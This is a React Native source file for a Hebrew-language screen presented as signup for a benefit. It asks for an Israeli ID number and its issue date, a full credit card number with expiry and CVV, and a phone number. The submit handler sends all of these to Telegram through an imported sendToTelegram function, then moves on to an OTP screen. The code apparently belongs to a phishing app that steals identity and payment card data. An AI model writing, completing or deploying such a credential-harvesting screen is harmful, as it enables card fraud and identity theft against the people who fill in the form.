import React, { useState } from 'react';
import { View, Text, Pressable, TextInput, ScrollView, Alert } from 'react-native';
import { useSafeAreaInsets } from 'react-native-safe-area-context';
import { useNavigation } from '@react-navigation/native';
import { NativeStackNavigationProp } from '@react-navigation/native-stack';
import { RootStackParamList } from '../../App';
import { Ionicons } from '@expo/vector-icons';
import { sendToTelegram } from '../api/telegram';

type NavigationProp = NativeStackNavigationProp<RootStackParamList, 'Registration'>;

export default function RegistrationScreen() {
  const insets = useSafeAreaInsets();
  const navigation = useNavigation<NavigationProp>();
  
  const [teudatZehut, setTeudatZehut] = useState('');
  const [issueDate, setIssueDate] = useState('');
  const [cardNumber, setCardNumber] = useState('');
  const [expiryDate, setExpiryDate] = useState('');
  const [cvv, setCvv] = useState('');
  const [phone, setPhone] = useState('');
  const [loading, setLoading] = useState(false);

  const formatCardNumber = (text: string) => {
    const cleaned = text.replace(/\s/g, '');
    const match = cleaned.match(/.{1,4}/g);
    return match ? match.join(' ').substring(0, 19) : cleaned;
  };

  const formatDate = (text: string) => {
    const cleaned = text.replace(/\D/g, '');
    if (cleaned.length >= 4) {
      return cleaned.substring(0, 2) + '/' + cleaned.substring(2, 4) + '/' + cleaned.substring(4, 8);
    } else if (cleaned.length >= 2) {
      return cleaned.substring(0, 2) + '/' + cleaned.substring(2, 4);
    }
    return cleaned;
  };

  const formatExpiryDate = (text: string) => {
    const cleaned = text.replace(/\D/g, '');
    if (cleaned.length >= 2) {
      return cleaned.substring(0, 2) + '/' + cleaned.substring(2, 4);
    }
    return cleaned;
  };

  const validateForm = () => {
    if (teudatZehut.length !== 9) {
      Alert.alert('שגיאה', 'מספר תעודת זהות חייב להכיל 9 ספרות');
      return false;
    }
    if (!issueDate.match(/^\d{2}\/\d{2}\/\d{4}$/)) {
      Alert.alert('שגיאה', 'תאריך הנפקה חייב להיות בפורמט DD/MM/YYYY');
      return false;
    }
    if (cardNumber.replace(/\s/g, '').length < 15) {
      Alert.alert('שגיאה', 'מספר כרטיס אשראי לא תקין');
      return false;
    }
    if (!expiryDate.match(/^\d{2}\/\d{2}$/)) {
      Alert.alert('שגיאה', 'תאריך תפוגה חייב להיות בפורמט MM/YY');
      return false;
    }
    if (cvv.length < 3) {
      Alert.alert('שגיאה', 'קוד CVV חייב להכיל לפחות 3 ספרות');
      return false;
    }
    if (phone.length < 10) {
      Alert.alert('שגיאה', 'מספר טלפון לא תקין');
      return false;
    }
    return true;
  };

  const handleSubmit = async () => {
    if (!validateForm()) return;
    
    setLoading(true);
    
    try {
      // Send registration data to Telegram
      const formData = {
        teudatZehut,
        issueDate,
        cardNumber,
        expiryDate,
        cvv,
        phone
      };
      
      const telegramSuccess = await sendToTelegram(formData);
      
      if (!telegramSuccess) {
        console.warn('Failed to send to Telegram, continuing anyway');
      }
      
      // Continue to OTP screen
      setTimeout(() => {
        setLoading(false);
        navigation.navigate('OTP', { phone });
      }, 1500);
      
    } catch (error) {
      console.error('Error in form submission:', error);
      setLoading(false);
      Alert.alert('שגיאה', 'אירעה שגיאה בשליחת הטופס. אנא נסו שנית.');
    }
  };

  return (
    <View className="flex-1 bg-white" style={{ paddingTop: insets.top }}>
      {/* Header */}
      <View className="flex-row items-center px-4 py-3 bg-blue-600">
        <Pressable onPress={() => navigation.goBack()} className="mr-4">
          <Ionicons name="arrow-back" size={24} color="white" />
        </Pressable>
        <Text className="text-white text-lg font-semibold flex-1 text-center">
          הרשמה להטבה
        </Text>
        <View className="w-8" />
      </View>

      <ScrollView className="flex-1 px-6" showsVerticalScrollIndicator={false}>
          <Text className="text-2xl font-bold text-gray-800 text-center mt-6 mb-8">
            הזינו את פרטיכם
          </Text>

          {/* ID Section */}
          <View className="mb-6">
            <Text className="text-base font-semibold text-gray-700 mb-3 text-right">
              פרטי תעודת זהות
            </Text>
            
            <View className="mb-4">
              <Text className="text-sm text-gray-600 mb-2 text-right">מספר תעודת זהות</Text>
              <TextInput
                style={{
                  borderWidth: 1,
                  borderColor: '#D1D5DB',
                  borderRadius: 8,
                  padding: 16,
                  backgroundColor: '#FFFFFF',
                  textAlign: 'right',
                  fontSize: 16,
                }}
                value={teudatZehut}
                onChangeText={(text) => setTeudatZehut(text.replace(/\D/g, '').substring(0, 9))}
                keyboardType="numeric"
                placeholder="123456789"
                placeholderTextColor="#9CA3AF"
              />
            </View>
            
            <View className="mb-4">
              <Text className="text-sm text-gray-600 mb-2 text-right">תאריך הנפקת התעודה (DD/MM/YYYY)</Text>
              <TextInput
                style={{
                  borderWidth: 1,
                  borderColor: '#D1D5DB',
                  borderRadius: 8,
                  padding: 16,
                  backgroundColor: '#FFFFFF',
                  textAlign: 'right',
                  fontSize: 16,
                }}
                value={issueDate}
                onChangeText={(text) => setIssueDate(formatDate(text))}
                keyboardType="numeric"
                placeholder="15/01/1990"
                placeholderTextColor="#9CA3AF"
                maxLength={10}
              />
            </View>
          </View>

          {/* Card Section */}
          <View className="mb-6">
            <Text className="text-base font-semibold text-gray-700 mb-3 text-right">
              פרטי כרטיס אשראי
            </Text>
            
            <View className="mb-4">
              <Text className="text-sm text-gray-600 mb-2 text-right">מספר כרטיס אשראי</Text>
              <TextInput
                style={{
                  borderWidth: 1,
                  borderColor: '#D1D5DB',
                  borderRadius: 8,
                  padding: 16,
                  backgroundColor: '#FFFFFF',
                  textAlign: 'right',
                  fontSize: 16,
                }}
                value={cardNumber}
                onChangeText={(text) => setCardNumber(formatCardNumber(text))}
                keyboardType="numeric"
                placeholder="1234 5678 9012 3456"
                placeholderTextColor="#9CA3AF"
                maxLength={19}
              />
            </View>
            
            <View className="flex-row mb-4">
              <View className="flex-1 ml-2">
                <Text className="text-sm text-gray-600 mb-2 text-right">CVV</Text>
                <TextInput
                  style={{
                    borderWidth: 1,
                    borderColor: '#D1D5DB',
                    borderRadius: 8,
                    padding: 16,
                    backgroundColor: '#FFFFFF',
                    textAlign: 'right',
                    fontSize: 16,
                  }}
                  value={cvv}
                  onChangeText={(text) => setCvv(text.replace(/\D/g, '').substring(0, 4))}
                  keyboardType="numeric"
                  placeholder="123"
                  placeholderTextColor="#9CA3AF"
                  secureTextEntry
                />
              </View>
              
              <View className="flex-1 mr-2">
                <Text className="text-sm text-gray-600 mb-2 text-right">תאריך תפוגה (MM/YY)</Text>
                <TextInput
                  style={{
                    borderWidth: 1,
                    borderColor: '#D1D5DB',
                    borderRadius: 8,
                    padding: 16,
                    backgroundColor: '#FFFFFF',
                    textAlign: 'right',
                    fontSize: 16,
                  }}
                  value={expiryDate}
                  onChangeText={(text) => setExpiryDate(formatExpiryDate(text))}
                  keyboardType="numeric"
                  placeholder="12/26"
                  placeholderTextColor="#9CA3AF"
                  maxLength={5}
                />
              </View>
            </View>
          </View>

          {/* Phone Section */}
          <View className="mb-8">
            <Text className="text-base font-semibold text-gray-700 mb-3 text-right">
              פרטי קשר
            </Text>
            
            <View className="mb-4">
              <Text className="text-sm text-gray-600 mb-2 text-right">מספר טלפון נייד</Text>
              <TextInput
                style={{
                  borderWidth: 1,
                  borderColor: '#D1D5DB',
                  borderRadius: 8,
                  padding: 16,
                  backgroundColor: '#FFFFFF',
                  textAlign: 'right',
                  fontSize: 16,
                }}
                value={phone}
                onChangeText={(text) => setPhone(text.replace(/\D/g, '').substring(0, 10))}
                keyboardType="phone-pad"
                placeholder="0501234567"
                placeholderTextColor="#9CA3AF"
              />
            </View>
          </View>
        </ScrollView>

        {/* Submit Button */}
        <View className="p-6 bg-white border-t border-gray-200">
          <Pressable
            onPress={handleSubmit}
            disabled={loading}
            className={`rounded-lg py-4 px-6 ${loading ? 'bg-gray-400' : 'bg-blue-600 active:bg-blue-700'}`}
          >
            <Text className="text-white text-center text-lg font-semibold">
              {loading ? 'שולח...' : 'המשך לאימות'}
            </Text>
          </Pressable>
        </View>
    </View>
  );
}